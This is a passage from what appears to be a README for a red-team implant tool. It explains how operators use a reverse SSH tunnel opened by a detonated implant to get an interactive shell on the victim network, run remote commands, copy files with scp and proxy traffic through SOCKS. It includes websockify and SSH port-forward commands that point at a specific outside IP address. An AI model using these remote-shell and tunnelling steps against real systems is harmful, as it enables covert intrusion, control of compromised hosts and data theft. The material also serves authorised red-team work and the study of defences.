## Operation

After the implant has been detonated, and hopefully successfully reached the Red SSH host and initiated a reverse tunnel on it, RTOs can come in into the host from anotehr network and initiate interaction with the `ImplantID` in a secure manner.  

```
### PHASE IV: RTO Guidance ###
-----------------------------------------------

RTOs can connect to the new implant channel by connecting to Red rendezvous ports exposed by the implant on Red network.

Examples:
    For SSH interactive shell: ssh operator@127.0.0.1 -p 2022
    For SSH batch exec: ssh operator@127.0.0.1 -p 2022 /path/command/on/blue
    For SCP: scp -P 2022 /path/to/file/on/red  operator@127.0.0.1:/path/to/file/on/blue"

Note: To use SOCKS in browser point browser to 127.0.0.1:1080 or for system wide coverage use proxychains with the same configuration
```

## A word on C2s:

C2s to capture the functionality of SSH and Websocket can be built as a separate project. The focus of this project is the Implant. In fact, in our view the C2s should accmodate the capabilities of the implants as they have a lot more resources to do so on the Red systems. The design of the Implant suggests that the *progressive* nature of such connection is paramount. It achieves modularity and flexibility with off the shelf components that could be swapped in and out as needed.


For example, a `websockify` project can be used to unwrap websocket encapsulation and forward traffic to an SSH port on another hop.

```bash
./websockify.py --ssl-only  --cert=/Users/dimas/Code/go/src/sshpipe/websocketd/sslcert.pem --key=/Users/dimas/Code/go/src/sshpipe/websocketd/sslkey.pem 8080 167.99.88.24:22
``` 

RTOs are free to use the standard SSH client to the local SSH tunnel on Red host to proxy sessions in the background:

```bash
ssh  -N -f -q  -L 127.0.0.1:1080:127.0.0.1:1080 root@167.99.88.24
``` 

[![asciicast](https://asciinema.org/a/957pumL8VsTMWtb1rSNLDTcoj.svg)](https://asciinema.org/a/957pumL8VsTMWtb1rSNLDTcoj)


<script id="asciicast-957pumL8VsTMWtb1rSNLDTcoj" src="https://asciinema.org/a/957pumL8VsTMWtb1rSNLDTcoj.js" async></script>